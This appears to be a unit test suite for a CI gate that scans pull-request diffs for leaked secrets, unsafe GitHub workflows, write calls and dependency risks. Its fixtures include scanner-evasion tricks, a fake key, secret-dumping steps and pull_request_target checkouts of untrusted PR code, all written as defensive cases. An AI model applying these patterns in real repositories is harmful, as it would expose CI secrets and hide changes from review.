"""Unit tests for tools/sdqg/sdqg_check.py.

Each test builds a tiny throwaway git repo, makes a base commit and a PR
commit, runs the checker on that diff, and checks the tier and the result
lines. Run them with:

    python3 -m unittest discover -s tools/sdqg/tests -v

Secret-looking values are built at run time from pieces, so this file never
contains a literal credential and the checker does not flag its own tests.
"""
from __future__ import annotations

import contextlib
import io
import json
import os
import subprocess
import sys
import tempfile
import unittest
from pathlib import Path

HERE = Path(__file__).resolve().parent
sys.path.insert(0, str(HERE.parent))

import sdqg_check as sc  # noqa: E402

# The checker appends to GITHUB_STEP_SUMMARY when it is set; these runs must not
# land in a real workflow's summary.
os.environ.pop("GITHUB_STEP_SUMMARY", None)


def sh(repo: Path, *args: str) -> str:
    env = dict(os.environ, GIT_AUTHOR_NAME="t", GIT_AUTHOR_EMAIL="t@example.invalid",
               GIT_COMMITTER_NAME="t", GIT_COMMITTER_EMAIL="t@example.invalid")
    proc = subprocess.run(["git", *args], cwd=repo, capture_output=True, env=env, check=True)
    return proc.stdout.decode()


class Repo:
    """A throwaway repo with a base commit on main and a PR commit on pr."""

    def __init__(self, base_files: dict[str, str]):
        self._td = tempfile.TemporaryDirectory()
        self.path = Path(self._td.name) / "bus-tracker"
        self.path.mkdir()
        sh(self.path, "init", "-q", "-b", "main")
        sh(self.path, "config", "commit.gpgsign", "false")
        self.write(base_files)
        sh(self.path, "add", "-A")
        sh(self.path, "commit", "-q", "--allow-empty", "-m", "base")
        sh(self.path, "checkout", "-q", "-b", "pr")

    def write(self, files: dict[str, str | None]):
        for rel, text in files.items():
            p = self.path / rel
            if text is None:
                p.unlink()
                continue
            p.parent.mkdir(parents=True, exist_ok=True)
            p.write_text(text, encoding="utf-8")

    def pr(self, files: dict[str, str | None]):
        self.write(files)
        sh(self.path, "add", "-A")
        sh(self.path, "commit", "-q", "--allow-empty", "-m", "pr")
        return self

    def run(self, *extra: str, prior: str = "none"):
        out_dir = Path(self._td.name) / "out"
        argv = ["--repo-dir", str(self.path), "--base", "main", "--head", "pr", "--repo", "bus-tracker",
                "--prior", prior, "--out-dir", str(out_dir), *extra]
        buf = io.StringIO()
        with contextlib.redirect_stdout(buf):
            code = sc.main(argv)
        result = json.loads((out_dir / "sdqg-result.json").read_text())
        return code, buf.getvalue(), result

    def close(self):
        self._td.cleanup()


def status_of(result: dict, rule: str) -> list[str]:
    return [r["status"] for r in result["results"] if rule in r["rules"]]


class Base(unittest.TestCase):
    def repo(self, base_files=None) -> Repo:
        r = Repo(base_files or {"README.md": "# demo\n"})
        self.addCleanup(r.close)
        return r


class TierTests(Base):
    def test_small_plain_doc_change_is_light(self):
        r = self.repo({"docs/notes.md": "one\n"}).pr({"docs/notes.md": "one\ntwo\n"})
        code, _, res = r.run()
        self.assertEqual(res["tier"], "light")
        self.assertEqual(code, 0)

    def test_readme_is_a_policy_doc_so_not_light(self):
        r = self.repo().pr({"README.md": "# demo\nmore\n"})
        _, _, res = r.run()
        self.assertEqual(res["tier"], "standard")

    def test_comment_only_code_is_light(self):
        r = self.repo({"lib/a.mjs": "export const a = 1;\n"}).pr(
            {"lib/a.mjs": "// explain a\nexport const a = 1;\n"})
        _, _, res = r.run()
        self.assertEqual(res["tier"], "light")

    def test_code_change_is_standard(self):
        r = self.repo({"lib/a.mjs": "export const a = 1;\n"}).pr({"lib/a.mjs": "export const a = 2;\n"})
        _, _, res = r.run()
        self.assertEqual(res["tier"], "standard")

    def test_over_400_lines_is_full(self):
        r = self.repo({"docs/notes.md": "x\n"}).pr({"docs/notes.md": "".join(f"line {i}\n" for i in range(420))})
        _, out, res = r.run()
        self.assertEqual(res["tier"], "full")
        self.assertIn("changed_lines_over", (Path(r._td.name) / "out" / "sdqg-summary.md").read_text())

    def test_storage_call_in_code_forces_full(self):
        r = self.repo({"lib/a.mjs": "export const a = 1;\n"}).pr(
            {"lib/a.mjs": "export const a = () => localStorage.getItem('x');\n"})
        _, _, res = r.run()
        self.assertEqual(res["tier"], "full")

    def test_same_word_in_a_doc_does_not_force_full(self):
        r = self.repo({"docs/notes.md": "one\n"}).pr({"docs/notes.md": "one\nwe use localStorage\n"})
        _, _, res = r.run()
        self.assertEqual(res["tier"], "light")

    def test_deploy_label_raises_to_full(self):
        r = self.repo({"docs/notes.md": "one\n"}).pr({"docs/notes.md": "one\ntwo\n"})
        _, _, res = r.run("--label", "sdqg:deploy")
        self.assertEqual(res["tier"], "full")
        self.assertIn("trigger/M-deploy-gate.md", res["modules"])

    def test_prior_fail_is_not_light(self):
        r = self.repo({"docs/notes.md": "one\n"}).pr({"docs/notes.md": "one\ntwo\n"})
        _, _, res = r.run(prior="fail")
        self.assertEqual(res["tier"], "standard")

    def test_unknown_prior_runs_force_full(self):
        r = self.repo({"docs/notes.md": "one\n"}).pr({"docs/notes.md": "one\ntwo\n"})
        _, _, res = r.run(prior="unknown")
        self.assertEqual(res["tier"], "full")

    def test_deleting_source_forces_full(self):
        r = self.repo({"lib/a.mjs": "export const a = 1;\n", "lib/b.mjs": "x\n"}).pr({"lib/b.mjs": None})
        _, _, res = r.run()
        self.assertEqual(res["tier"], "full")


class SecretTests(Base):
    def test_live_looking_key_fails_and_is_not_printed(self):
        key = "AK" + "IA" + "ABCDEFGHIJKLMNOP"
        r = self.repo({"lib/a.mjs": "x\n"}).pr({"lib/a.mjs": f"const k = '{key}';\n"})
        code, out, res = r.run()
        self.assertEqual(code, 1)
        self.assertIn("FAIL", status_of(res, "PM2"))
        self.assertNotIn(key, out)
        self.assertNotIn(key, json.dumps(res))
        self.assertEqual(res["tier"], "full")

    def test_env_file_fails_but_example_is_review(self):
        r = self.repo().pr({".env": "A=1\n"})
        code, _, res = r.run()
        self.assertEqual(code, 1)
        self.assertIn("FAIL", status_of(res, "PM2"))
        r2 = self.repo().pr({".env.example": "A=\n"})
        code2, _, res2 = r2.run()
        self.assertEqual(code2, 0)
        self.assertIn("REVIEW", status_of(res2, "PM2"))


class OutputTests(Base):
    def test_key_in_a_log_tail_is_redacted(self):
        self.assertNotIn("AKIA", sc.redact("x " + "AK" + "IA" + "ABCDEFGHIJKLMNOP"))
        self.assertNotIn("::", sc.for_log("::error::boom"))

    def test_checker_from_pr_is_flagged(self):
        r = self.repo({"docs/notes.md": "one\n"}).pr({"docs/notes.md": "one\ntwo\n"})
        _, _, res = r.run("--checker-from-pr")
        self.assertIn("REVIEW", status_of(res, "A2"))


class PatchParsingTests(Base):
    def test_removed_sql_comment_is_not_a_header(self):
        r = self.repo({"db/x.sql": "-- old comment\nselect 1;\n"}).pr({"db/x.sql": "select 1;\n"})
        diff = sc.collect_diff(r.path, "main", "pr")
        (c,) = diff.changes
        self.assertEqual(c.removed_lines, ["-- old comment"])
        self.assertEqual(diff.errors, [])

    def test_deleted_file_lines_are_read(self):
        r = self.repo({"lib/a.mjs": "one\ntwo\n"}).pr({"lib/a.mjs": None})
        diff = sc.collect_diff(r.path, "main", "pr")
        (c,) = diff.changes
        self.assertEqual(c.status, "D")
        self.assertEqual(c.removed_lines, ["one", "two"])

    def test_added_line_numbers(self):
        r = self.repo({"lib/a.mjs": "a\nb\nc\n"}).pr({"lib/a.mjs": "a\nB\nc\nd\n"})
        diff = sc.collect_diff(r.path, "main", "pr")
        self.assertEqual(diff.changes[0].added_lines, [(2, "B"), (4, "d")])


class HiddenLineTests(Base):
    """Ways a PR could hide added lines from the scanners. Each must still FAIL."""

    @staticmethod
    def key():
        return "AK" + "IA" + "ABCDEFGHIJKLMNOP"

    def assert_secret_found(self, r):
        code, _, res = r.run()
        self.assertEqual(code, 1)
        self.assertIn("FAIL", status_of(res, "PM2"))

    def test_path_with_a_space(self):
        self.assert_secret_found(self.repo().pr({"app/my file.ts": f"const k = '{self.key()}';\n"}))

    def test_path_with_a_quote(self):
        self.assert_secret_found(self.repo().pr({'lib/a"b.ts': f"const k = '{self.key()}';\n"}))

    def test_gitattributes_no_diff(self):
        self.assert_secret_found(self.repo().pr({".gitattributes": "*.tsx -diff\n",
                                                 "app/a.tsx": f"const k = '{self.key()}';\n"}))

    def test_nul_byte_in_file(self):
        self.assert_secret_found(self.repo().pr({"lib/a.ts": f"// \0 x\nconst k = '{self.key()}';\n"}))

    def test_form_feed_on_the_line(self):
        self.assert_secret_found(self.repo().pr({"lib/a.ts": f"const ok = 1;\fconst k = '{self.key()}';\n"}))

    def test_form_feed_then_fake_header(self):
        self.assert_secret_found(self.repo().pr(
            {"lib/a.ts": f"const ok = 1;\fdiff --git a/x b/x\nconst k = '{self.key()}';\n"}))

    def test_private_field_is_not_a_comment(self):
        r = self.repo({"lib/a.ts": "class A {}\n"}).pr({"lib/a.ts": "class A {}\n#x = 1\n"})
        _, _, res = r.run()
        self.assertNotEqual(res["tier"], "light")


class GlobTests(unittest.TestCase):
    def test_double_star_and_folder_prefix(self):
        self.assertTrue(sc.path_matches("app/x/y.tsx", "app/**"))
        self.assertTrue(sc.path_matches("deep/a/b/c.tsx", "**/*.tsx"))
        self.assertTrue(sc.path_matches("top.tsx", "**/*.tsx"))
        self.assertTrue(sc.path_matches("A/Docs/Readme.MD", "**/readme*"))
        self.assertTrue(sc.path_matches("src/agents/x.ts", "**/agents"))  # a folder pattern covers its files
        self.assertFalse(sc.path_matches("lib/a.ts", "app/**"))


class WorkflowTests(Base):
    def test_pull_request_target_checkout_fails(self):
        wf = ("on:\n  pull_request_target:\njobs:\n  a:\n    runs-on: ubuntu-24.04\n    steps:\n"
              "      - uses: actions/checkout@v4\n        with:\n          ref: ${{ github.event.pull_request.head.sha }}\n")
        r = self.repo().pr({".github/workflows/x.yml": wf})
        code, _, res = r.run()
        self.assertEqual(code, 1)
        self.assertIn("FAIL", status_of(res, "SEC10"))

    def test_scalar_pull_request_target_with_secrets_fails(self):
        wf = ("on: pull_request_target\njobs:\n  a:\n    runs-on: ubuntu-24.04\n    steps:\n"
              "      - run: echo ${{ secrets.X }}\n")
        code, _, res = self.repo().pr({".github/workflows/x.yml": wf}).run()
        self.assertEqual(code, 1)
        self.assertIn("FAIL", status_of(res, "SEC11"))

    def test_quoted_write_all_fails(self):
        wf = ('"on": push\npermissions: "write-all"\njobs:\n  a:\n    runs-on: ubuntu-24.04\n'
              "    steps:\n      - run: echo hi\n")
        code, _, _ = self.repo().pr({".github/workflows/x.yml": wf}).run()
        self.assertEqual(code, 1)

    def test_workflow_run_with_pr_head_fails(self):
        wf = ("on:\n  workflow_run:\n    workflows: [CI]\njobs:\n  a:\n    runs-on: ubuntu-24.04\n    steps:\n"
              "      - uses: actions/checkout@v5\n        with:\n          ref: ${{ github.event.workflow_run.head_sha }}\n")
        code, _, res = self.repo().pr({".github/workflows/x.yml": wf}).run()
        self.assertEqual(code, 1)
        self.assertIn("FAIL", status_of(res, "SEC10"))

    def test_plain_pull_request_workflow_passes(self):
        wf = ("on: pull_request\npermissions:\n  contents: read\njobs:\n  a:\n    runs-on: ubuntu-24.04\n"
              "    steps:\n      - run: echo hi\n")
        r = self.repo().pr({".github/workflows/x.yml": wf})
        code, _, res = r.run("--public")
        self.assertEqual(code, 0)
        self.assertIn("PASS", status_of(res, "SEC10"))


class WriteCallTests(Base):
    def test_post_in_ui_fails(self):
        r = self.repo({"app/a.tsx": "export {}\n"}).pr(
            {"app/a.tsx": "fetch('/api/x', { method: 'POST' });\n"})
        code, _, res = r.run()
        self.assertEqual(code, 1)
        self.assertIn("FAIL", status_of(res, "PM1"))

    def test_set_delete_is_review_not_fail(self):
        r = self.repo({"app/a.tsx": "export {}\n"}).pr({"app/a.tsx": "seen.delete(id);\n"})
        code, _, res = r.run()
        self.assertEqual(code, 0)
        self.assertEqual(sorted(status_of(res, "PM1")), ["PASS", "REVIEW"])

    def test_supabase_write_fails(self):
        r = self.repo({"app/a.tsx": "export {}\n"}).pr(
            {"app/a.tsx": "supabase.from('t').insert(row);\n"})
        code, _, res = r.run()
        self.assertEqual(code, 1)
        self.assertIn("FAIL", status_of(res, "PM1"))

    def test_write_method_in_a_comment_is_review(self):
        r = self.repo({"app/a.tsx": "export {}\n"}).pr(
            {"app/a.tsx": "// The server example uses method: 'POST'\nexport {}\n"})
        code, _, res = r.run()
        self.assertNotIn("FAIL", status_of(res, "PM1"))
        self.assertIn("REVIEW", status_of(res, "PM1"))

    def test_comment_hides_nothing_real(self):
        cases = [
            "supabase.from('t').insert(row); // old: method: 'POST'",
            "fetch(u, { headers: { Accept: '*/*' }, method: 'POST' });",
            "fetch('//api.example.com/x', { method: 'POST' });",
            "fetch(`${base}//v1`, { method: 'POST' });",
            "/* note */ fetch(u, { method: 'POST' });",
            "#send() { return fetch(u, { method: 'POST' }); }",
            "  * 2, fetch(u, { method: 'DELETE' })",
        ]
        for line in cases:
            with self.subTest(line=line):
                r = self.repo({"app/a.tsx": "export {}\n"}).pr({"app/a.tsx": line + "\n"})
                _, _, res = r.run()
                self.assertIn("FAIL", status_of(res, "PM1"))

    def test_post_after_a_url_still_fails(self):
        r = self.repo({"app/a.tsx": "export {}\n"}).pr(
            {"app/a.tsx": "fetch('https://x.example/api', { method: 'POST' });\n"})
        _, _, res = r.run()
        self.assertIn("FAIL", status_of(res, "PM1"))


class StorageKeyTests(Base):
    KEY = '"pace-demo-v1"'

    def test_removed_key_fails(self):
        r = self.repo({"app/k.ts": f"export const K = {self.KEY};\n", "CLAUDE.md": "pace-demo-v1\n"}).pr(
            {"app/k.ts": "export const K = null;\n"})
        code, _, res = r.run()
        self.assertEqual(code, 1)
        self.assertIn("FAIL", status_of(res, "D2.6"))

    def test_removed_key_marked_no_longer_read_passes(self):
        r = self.repo({"app/k.ts": f"export const K = {self.KEY};\n", "CLAUDE.md": "pace-demo-v1\n"}).pr(
            {"app/k.ts": "export const K = null;\n", "CLAUDE.md": "pace-demo-v1 NO LONGER READ\n"})
        _, _, res = r.run()
        self.assertEqual(status_of(res, "D2.6"), ["PASS"])

    def test_new_key_must_be_in_claude_md(self):
        r = self.repo({"app/k.ts": "export {}\n", "CLAUDE.md": "keys:\n"}).pr(
            {"app/k.ts": f"export const K = {self.KEY};\n"})
        code, _, res = r.run()
        self.assertEqual(code, 1)
        self.assertIn("FAIL", status_of(res, "L-049"))
        r2 = self.repo({"app/k.ts": "export {}\n", "CLAUDE.md": "keys:\n"}).pr(
            {"app/k.ts": f"export const K = {self.KEY};\n", "CLAUDE.md": "keys:\npace-demo-v1\n"})
        _, _, res2 = r2.run()
        self.assertEqual(status_of(res2, "L-049"), ["PASS"])


class DependencyTests(Base):
    def test_range_version_and_missing_lockfile_fail(self):
        r = self.repo({"package.json": json.dumps({"dependencies": {}})}).pr(
            {"package.json": json.dumps({"dependencies": {"left-pad": "^1.3.0"}})})
        code, out, res = r.run()
        self.assertEqual(code, 1)
        self.assertIn("not an exact pinned version", out)
        self.assertIn("no lockfile", out)

    def test_exact_pin_with_lockfile_is_review_and_full(self):
        r = self.repo({"package.json": json.dumps({"dependencies": {}}), "package-lock.json": "{}"}).pr(
            {"package.json": json.dumps({"dependencies": {"left-pad": "1.3.0"}}), "package-lock.json": "{\n}\n"})
        code, _, res = r.run()
        self.assertEqual(code, 0)
        self.assertEqual(status_of(res, "PM6"), ["REVIEW"])
        self.assertEqual(res["tier"], "full")


class MoreDependencyTests(Base):
    def test_lockfile_only_change_is_review(self):
        r = self.repo({"package-lock.json": "{}\n"}).pr({"package-lock.json": "{\n}\n"})
        code, _, res = r.run()
        self.assertEqual(code, 0)
        self.assertEqual(status_of(res, "PM6"), ["REVIEW"])

    def test_scripts_change_is_review(self):
        r = self.repo({"package.json": json.dumps({"scripts": {"a": "x"}})}).pr(
            {"package.json": json.dumps({"scripts": {"a": "x", "postinstall": "y"}})})
        _, out, res = r.run()
        self.assertEqual(status_of(res, "PM6"), ["REVIEW"])
        self.assertIn("'scripts' changed", out)

    def test_extra_index_url_fails(self):
        r = self.repo().pr({"requirements.txt": "--extra-index-url https://example.invalid/simple\nx==1.0\n"})
        code, _, _ = r.run()
        self.assertEqual(code, 1)

    def test_hash_continuation_lines_pass(self):
        r = self.repo().pr({"requirements.txt": "x==1.0 \\\n    --hash=sha256:" + "a" * 64 + "\n"})
        code, _, res = r.run()
        self.assertEqual(code, 0)
        self.assertEqual(status_of(res, "PM6"), ["REVIEW"])


class StepResultTests(Base):
    def results_dir(self, exits: dict[str, int], tsc_head="", tsc_base="", tsc_exits=None) -> str:
        d = Path(tempfile.mkdtemp())
        self.addCleanup(lambda: [p.unlink() for p in d.iterdir()] and d.rmdir())
        for name, code in exits.items():
            (d / f"{name}.exit").write_text(str(code))
            (d / f"{name}.log").write_text(f"{name} log\n")
        (d / "tsc-head.log").write_text(tsc_head)
        (d / "tsc-base.log").write_text(tsc_base)
        head_exit, base_exit = tsc_exits or (2 if tsc_head else 0, 2 if tsc_base else 0)
        (d / "tsc-head.exit").write_text(str(head_exit))
        (d / "tsc-base.exit").write_text(str(base_exit))
        return str(d)

    def bundle(self, text="ok") -> str:
        d = Path(tempfile.mkdtemp())
        (d / "a.js").write_text(text)
        self.addCleanup(lambda: ((d / "a.js").unlink(), d.rmdir()))
        return str(d)

    ALL_OK = {"install": 0, "lint": 0, "build": 0, "tests-chicago": 0, "checker-deps": 0, "checker-tests": 0}

    def test_all_steps_ok_passes(self):
        r = self.repo({"lib/a.mjs": "a\n"}).pr({"lib/a.mjs": "b\n"})
        code, _, _ = r.run("--results-dir", self.results_dir(self.ALL_OK), "--bundle-dir", self.bundle())
        self.assertEqual(code, 0)

    def test_lint_failure_fails(self):
        r = self.repo({"lib/a.mjs": "a\n"}).pr({"lib/a.mjs": "b\n"})
        code, _, res = r.run("--results-dir", self.results_dir(dict(self.ALL_OK, lint=1)), "--bundle-dir", self.bundle())
        self.assertEqual(code, 1)
        self.assertIn("FAIL", status_of(res, "A3"))

    def test_missing_step_is_blocked(self):
        ok = dict(self.ALL_OK)
        del ok["tests-chicago"]
        r = self.repo({"lib/a.mjs": "a\n"}).pr({"lib/a.mjs": "b\n"})
        code, _, res = r.run("--results-dir", self.results_dir(ok), "--bundle-dir", self.bundle())
        self.assertEqual(code, 1)
        self.assertIn("BLOCKED", status_of(res, "S6"))

    def test_new_tsc_error_is_review_and_baseline_is_ignored(self):
        old = "lib/old.ts(1,1): error TS2322: Type 'a' is not assignable.\n"
        new = "lib/a.mjs(1,1): error TS2304: Cannot find name 'b'.\n"
        r = self.repo({"lib/a.mjs": "a\n"}).pr({"lib/a.mjs": "b\n"})
        code, _, res = r.run("--results-dir", self.results_dir(self.ALL_OK, old + new, old), "--bundle-dir", self.bundle())
        self.assertEqual(code, 0)
        tsc = [x for x in res["results"] if x["title"].startswith("tsc")]
        self.assertEqual(tsc[0]["status"], "REVIEW")
        self.assertTrue(any("new in changed lines: lib/a.mjs:1" in e for e in tsc[0]["evidence"]))

    def test_fixed_and_reintroduced_error_is_new(self):
        r = self.repo({"lib/a.ts": "let x: number = 'a';\nok();\nok();\n"}).pr(
            {"lib/a.ts": "let x: number = 1;\nok();\nlet y: number = 'a';\n"})
        base = "lib/a.ts(1,5): error TS2322: Type 'string' is not assignable to type 'number'.\n"
        head = "lib/a.ts(3,5): error TS2322: Type 'string' is not assignable to type 'number'.\n"
        _, _, res = r.run("--results-dir", self.results_dir(self.ALL_OK, head, base), "--bundle-dir", self.bundle())
        tsc = [x for x in res["results"] if x["title"].startswith("tsc")]
        self.assertEqual(tsc[0]["status"], "REVIEW")

    def test_failed_checker_install_blocks(self):
        r = self.repo({"lib/a.mjs": "a\n"}).pr({"lib/a.mjs": "b\n"})
        code, _, res = r.run("--results-dir", self.results_dir(dict(self.ALL_OK, **{"checker-deps": 1})),
                             "--bundle-dir", self.bundle())
        self.assertEqual(code, 1)
        self.assertIn("BLOCKED", status_of(res, "E2m"))

    def test_unreadable_bundle_file_is_blocked(self):
        from unittest import mock
        real = Path.read_bytes
        def flaky(path):
            if path.name == "b.js":
                raise PermissionError(13, "Permission denied")
            return real(path)
        d = Path(self.bundle())
        (d / "b.js").write_text("x")
        self.addCleanup(lambda: (d / "b.js").exists() and (d / "b.js").unlink())
        with mock.patch.object(Path, "read_bytes", flaky):
            res = sc.check_bundle(d, True)
        self.assertEqual(res[0].status, "BLOCKED")

    def test_tsc_that_did_not_run_is_blocked(self):
        r = self.repo({"lib/a.mjs": "a\n"}).pr({"lib/a.mjs": "b\n"})
        code, _, res = r.run("--results-dir", self.results_dir(self.ALL_OK, "npx: could not determine executable\n", "",
                                                               tsc_exits=(1, 0)), "--bundle-dir", self.bundle())
        self.assertEqual(code, 1)
        tsc = [x for x in res["results"] if x["title"].startswith("tsc")]
        self.assertEqual(tsc[0]["status"], "BLOCKED")

    def test_tsc_config_error_without_a_file_counts(self):
        r = self.repo({"lib/a.mjs": "a\n"}).pr({"lib/a.mjs": "b\n"})
        code, _, res = r.run("--results-dir", self.results_dir(self.ALL_OK, "error TS18003: No inputs were found.\n", ""),
                             "--bundle-dir", self.bundle())
        tsc = [x for x in res["results"] if x["title"].startswith("tsc")]
        self.assertEqual(tsc[0]["status"], "REVIEW")

    def test_service_role_in_bundle_fails(self):
        r = self.repo({"lib/a.mjs": "a\n"}).pr({"lib/a.mjs": "b\n"})
        code, _, res = r.run("--results-dir", self.results_dir(self.ALL_OK),
                             "--bundle-dir", self.bundle("x=" + "service" + "_role"))
        self.assertEqual(code, 1)
        self.assertIn("FAIL", status_of(res, "D2.5"))

    def test_empty_bundle_is_blocked(self):
        d = Path(tempfile.mkdtemp())
        self.addCleanup(d.rmdir)
        r = self.repo({"lib/a.mjs": "a\n"}).pr({"lib/a.mjs": "b\n"})
        code, _, res = r.run("--results-dir", self.results_dir(self.ALL_OK), "--bundle-dir", str(d))
        self.assertEqual(code, 1)
        self.assertIn("BLOCKED", status_of(res, "D2.5"))

    def test_missing_results_folder_blocks_every_gate(self):
        r = self.repo({"lib/a.mjs": "a\n"}).pr({"lib/a.mjs": "b\n"})
        code, _, res = r.run("--results-dir", "/nonexistent/sdqg", "--bundle-dir", "/nonexistent/sdqg/bundle")
        self.assertEqual(code, 1)
        self.assertIn("BLOCKED", status_of(res, "S6"))
        self.assertIn("BLOCKED", status_of(res, "D2.5"))

    def test_missing_bundle_in_ci_is_blocked(self):
        r = self.repo({"lib/a.mjs": "a\n"}).pr({"lib/a.mjs": "b\n"})
        code, _, res = r.run("--results-dir", self.results_dir(self.ALL_OK))
        self.assertEqual(code, 1)
        self.assertIn("BLOCKED", status_of(res, "D2.5"))


class IdentityTests(Base):
    def test_wrong_claimed_sha_fails(self):
        r = self.repo({"lib/a.mjs": "a\n"}).pr({"lib/a.mjs": "b\n"})
        diff = sc.collect_diff(r.path, "main", "pr")
        res, sha = sc.check_identity(diff, "patch sha256: " + "0" * 64)
        self.assertEqual(res.status, "FAIL")
        res2, _ = sc.check_identity(diff, f"patch sha256: {sha}")
        self.assertEqual(res2.status, "PASS")


class SummaryTests(Base):
    def test_summary_lists_ai_rules_and_na_rows(self):
        r = self.repo({"docs/notes.md": "one\n"}).pr({"docs/notes.md": "one\ntwo\n"})
        _, _, res = r.run()
        self.assertTrue(res["ai_todo"])
        self.assertTrue(res["na_rows"], "light tier leaves H/S/K modules unloaded, so T3 rows are owed")
        self.assertEqual(res["premerge_checks"]["PM5"].split()[0], "owed")

    def test_rules_file_is_consistent(self):
        data = json.loads(sc.RULES_FILE.read_text())
        ids = [r["id"] for r in data["rules"]]
        self.assertEqual(len(ids), len(set(ids)), "rule IDs are unique")
        self.assertTrue({r["bucket"] for r in data["rules"]} <= {"CODE", "MIXED", "JUDGMENT", "INFO"})
        counts = {}
        for r in data["rules"]:
            counts[r["bucket"]] = counts.get(r["bucket"], 0) + 1
        self.assertEqual(counts, data["counts"])


class CodeRabbitRoundTests(Base):
    """Cases from the first CodeRabbit review of PR 68."""

    def test_symlink_replaced_by_file_is_parsed(self):
        r = self.repo({"lib/keep.ts": "x\n"})
        os.symlink("keep.ts", r.path / "lib" / "link.ts")
        sh(r.path, "add", "-A")
        sh(r.path, "commit", "-q", "--amend", "-m", "base")
        sh(r.path, "branch", "-f", "main")
        (r.path / "lib" / "link.ts").unlink()
        r.pr({"lib/link.ts": "export const a = 1;\n"})
        code, _, res = r.run()
        self.assertNotIn("BLOCKED", status_of(res, "T6"))

    def test_non_utf8_path_is_read(self):
        r = self.repo()
        name = os.fsencode(str(r.path / "lib")) + b"/caf\xe9.ts"
        os.makedirs(r.path / "lib", exist_ok=True)
        with open(name, "wb") as fh:
            fh.write(b"export const a = 1;\n")
        sh(r.path, "add", "-A")
        sh(r.path, "commit", "-q", "-m", "add")
        sh(r.path, "branch", "-f", "main")
        with open(name, "wb") as fh:
            fh.write(b"export const a = 2;\n")
        r.pr({})
        _, _, res = r.run()
        self.assertNotIn("BLOCKED", status_of(res, "T6"))

    def test_playwright_test_loads_c3_at_standard(self):
        r = self.repo({"tests/flow.ts": "import { test } from '@playwright/test';\ntest('a', () => {});\n"}).pr(
            {"tests/flow.ts": "import { test } from '@playwright/test';\ntest('b', () => {});\n"})
        _, _, res = r.run()
        self.assertEqual(res["tier"], "standard")
        self.assertTrue(any("C3-browser-guard" in m for m in res["modules"]))

    def test_plain_unit_test_does_not_load_c3(self):
        r = self.repo({"tests/a.test.mjs": "import test from 'node:test';\n"}).pr(
            {"tests/a.test.mjs": "import test from 'node:test';\ntest('a', () => {});\n"})
        _, _, res = r.run()
        self.assertEqual(res["tier"], "standard")
        self.assertFalse(any("C3-browser-guard" in m for m in res["modules"]))

    def test_single_quoted_key_rename_fails(self):
        r = self.repo({"app/a.ts": "const K = 'pace-demo-v1';\n", "CLAUDE.md": "pace-demo-v1\npace-demo-v2\n"}).pr(
            {"app/a.ts": "const K = 'pace-demo-v2';\n"})
        _, _, res = r.run()
        self.assertIn("FAIL", status_of(res, "D2.6"))

    def test_changing_only_the_quotes_is_not_a_rename(self):
        r = self.repo({"app/a.ts": 'const K = "pace-demo-v1";\n', "CLAUDE.md": "pace-demo-v1\n"}).pr(
            {"app/a.ts": "const K = 'pace-demo-v1';\n"})
        _, _, res = r.run()
        self.assertEqual(status_of(res, "D2.6"), ["PASS"])
        self.assertEqual(status_of(res, "L-049"), ["PASS"])

    def test_removed_with_check_is_review(self):
        pol = "create policy p on t for insert\n  to authenticated\n  with check (auth.uid() = owner);\n"
        r = self.repo({"supabase/migrations/1.sql": pol}).pr(
            {"supabase/migrations/1.sql": "create policy p on t for insert\n  to authenticated;\n"})
        _, _, res = r.run()
        self.assertIn("REVIEW", status_of(res, "D2.5"))

    def test_block_comment_star_continuation_is_not_light(self):
        r = self.repo({"lib/scale.ts": "const scale = 2\n  * 3;\n"}).pr({"lib/scale.ts": "const scale = 2\n  * 4;\n"})
        _, _, res = r.run()
        self.assertNotEqual(res["tier"], "light")

    def test_inactive_l_and_m_have_no_todo_rows_and_unbuilt_code_rules_do(self):
        r = self.repo({"lib/a.mjs": "a\n"}).pr({"lib/a.mjs": "".join(f"x{i}\n" for i in range(420))})
        _, _, res = r.run()
        self.assertEqual(res["tier"], "full")
        self.assertNotIn("M8", res["ai_todo"])
        self.assertNotIn("M3", res["ai_todo"])
        self.assertFalse([x for x in res["ai_todo"] if x.startswith("L") and x[1:2].isdigit()],
                         "no prior run, so L's steps are not owed")
        _, _, unk = r.run(prior="unknown")
        self.assertIn("L1", unk["ai_todo"], "unknown prior runs keep L's steps (T6)")
        _, _, dep = r.run("--label", "sdqg:deploy")
        self.assertIn("M8", dep["ai_todo"])
        self.assertNotIn("B4", dep["ai_todo"], "built CODE rules stay off the to-do list")

    def test_gate_change_is_flagged(self):
        r = self.repo().pr({"tools/sdqg/notes.md": "x\n"})
        _, _, res = r.run()
        self.assertIn("REVIEW", status_of(res, "A2"))

    def test_trigger_reason_is_literal_in_the_summary(self):
        r = self.repo().pr({"app/*bold*.tsx": "export {}\n"})
        _, _, _ = r.run()
        md = (Path(r._td.name) / "out" / "sdqg-summary.md").read_text()
        self.assertIn("- trigger: J-layout (`UI files changed: app/*bold*.tsx`)", md)


class SdqgReviewRoundTests(Base):
    """Findings BT68-F2 to F9 from the SD-QG review of PR 68."""

    def wf(self, run_line: str) -> str:
        return ("on: pull_request_target\npermissions:\n  contents: read\njobs:\n  a:\n    runs-on: ubuntu-24.04\n"
                f"    steps:\n      - run: {run_line}\n")

    def test_pwn_request_spellings_fail(self):
        lines = ["gh pr checkout 5 && npm ci",
                 "git fetch origin pull/${{ inputs.n }}/head && npm ci",
                 "git fetch origin refs/pull/1/head && npm ci",
                 "git fetch origin ${{ github.event.number }} && npm ci"]
        for line in lines:
            with self.subTest(line=line):
                code, _, res = self.repo().pr({".github/workflows/x.yml": self.wf(line)}).run()
                self.assertEqual(code, 1)
                self.assertIn("FAIL", status_of(res, "SEC10"))

    def test_labeler_that_only_names_the_pr_is_review(self):
        code, _, res = self.repo().pr(
            {".github/workflows/x.yml": self.wf("gh pr edit ${{ github.event.number }} --add-label x")}).run()
        self.assertNotIn("FAIL", status_of(res, "SEC10"))
        self.assertIn("REVIEW", status_of(res, "SEC10"))

    def test_whole_secrets_object_fails(self):
        inherit = ("on: pull_request_target\njobs:\n  a:\n    uses: ./.github/workflows/r.yml\n"
                   "    secrets: inherit\n")
        for wf in [self.wf("echo '${{ toJSON(secrets) }}'"), inherit]:
            with self.subTest(wf=wf):
                code, out, res = self.repo().pr({".github/workflows/x.yml": wf}).run()
                self.assertEqual(code, 1)
                self.assertIn("secrets used on pull_request_target", out)

    def test_array_from_is_not_database_context(self):
        r = self.repo({"app/x.tsx": "export {}\n"}).pr(
            {"app/x.tsx": "const a = Array.from(s);\n// supabase note\nnext.delete(n);\n"})
        code, _, res = r.run()
        self.assertNotIn("FAIL", status_of(res, "PM1"))
        self.assertIn("REVIEW", status_of(res, "PM1"))

